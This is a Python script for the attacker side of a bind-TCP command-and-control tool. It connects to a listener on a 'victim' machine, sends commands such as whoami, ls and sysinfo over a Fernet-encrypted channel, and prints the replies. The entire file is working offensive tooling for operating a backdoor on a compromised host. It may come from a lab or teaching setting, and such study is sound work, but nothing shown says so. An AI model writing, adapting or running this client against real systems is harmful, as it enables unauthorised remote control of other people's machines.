#!/usr/bin/env python3
"""
Bind TCP C2 Attacker Client - Runs on Attacker machine.
Connects to victim listener and sends commands.
"""

import argparse
import socket
import sys
from pathlib import Path

# Add parent directory to path for protocol import
sys.path.insert(0, str(Path(__file__).parent.parent))
from protocol import SecureChannel, ProtocolError


class BindC2AttackerClient:
    def __init__(self, host: str, port: int, key: bytes):
        self.host = host
        self.port = port
        self.channel = SecureChannel(key)
        self.sock = None
        self.running = False
    
    def connect(self):
        """Connect to the victim listener."""
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        try:
            self.sock.connect((self.host, self.port))
            print(f"[+] Connected to victim listener at {self.host}:{self.port}")
            self.running = True
            self._command_loop()
        except ConnectionRefusedError:
            print(f"[!] Connection refused - is listener running on {self.host}:{self.port}?")
        except Exception as e:
            print(f"[!] Connection failed: {e}")
        finally:
            self._cleanup()
    
    def _command_loop(self):
        """Send commands and receive responses."""
        print("\n[+] Available commands: whoami, pwd, ls, sysinfo, exit")
        print("[+] Type 'help' for command list\n")
        
        while self.running:
            try:
                cmd = input("c2> ").strip()
                if not cmd:
                    continue
                
                if cmd == "help":
                    self._print_help()
                    continue
                
                if cmd == "exit":
                    self._send_command(cmd)
                    print("[+] Exiting...")
                    break
                
                self._send_command(cmd)
                response = self._recv_response()
                if response is None:
                    print("[!] Connection lost")
                    break
                print(response)
                
            except KeyboardInterrupt:
                print("\n[!] Use 'exit' to quit cleanly")
            except EOFError:
                break
            except Exception as e:
                print(f"[!] Error: {e}")
                break
    
    def _send_command(self, cmd: str):
        """Send command to victim listener."""
        try:
            self.channel.send(self.sock, cmd.encode())
        except Exception as e:
            print(f"[!] Send failed: {e}")
            self.running = False
    
    def _recv_response(self) -> str:
        """Receive and decode response from victim."""
        try:
            data = self.channel.recv(self.sock)
            if data is None:
                return None
            return data.decode(errors='replace')
        except ProtocolError as e:
            print(f"[!] Protocol error: {e}")
            return None
        except Exception as e:
            print(f"[!] Receive failed: {e}")
            return None
    
    def _print_help(self):
        print("""
Available commands:
  whoami      - Get current user
  pwd         - Get current working directory
  ls [path]   - List directory contents
  sysinfo     - Get system information
  exit        - Close connection and exit
  help        - Show this help
        """)
    
    def _cleanup(self):
        """Clean up connection."""
        self.running = False
        if self.sock:
            try:
                self.sock.close()
            except:
                pass
        print("[+] Client disconnected")


def main():
    parser = argparse.ArgumentParser(description="Bind TCP C2 Attacker Client")
    parser.add_argument("--host", required=True, help="Victim listener IP address")
    parser.add_argument("--port", type=int, default=5555, help="Victim listener port (default: 5555)")
    parser.add_argument("--key", required=True, help="Fernet encryption key (base64)")
    args = parser.parse_args()
    
    # Validate key
    try:
        key = args.key.encode() if isinstance(args.key, str) else args.key
        from cryptography.fernet import Fernet
        Fernet(key)
    except Exception as e:
        print(f"[!] Invalid key: {e}")
        sys.exit(1)
    
    client = BindC2AttackerClient(args.host, args.port, key)
    client.connect()


if __name__ == "__main__":
    main()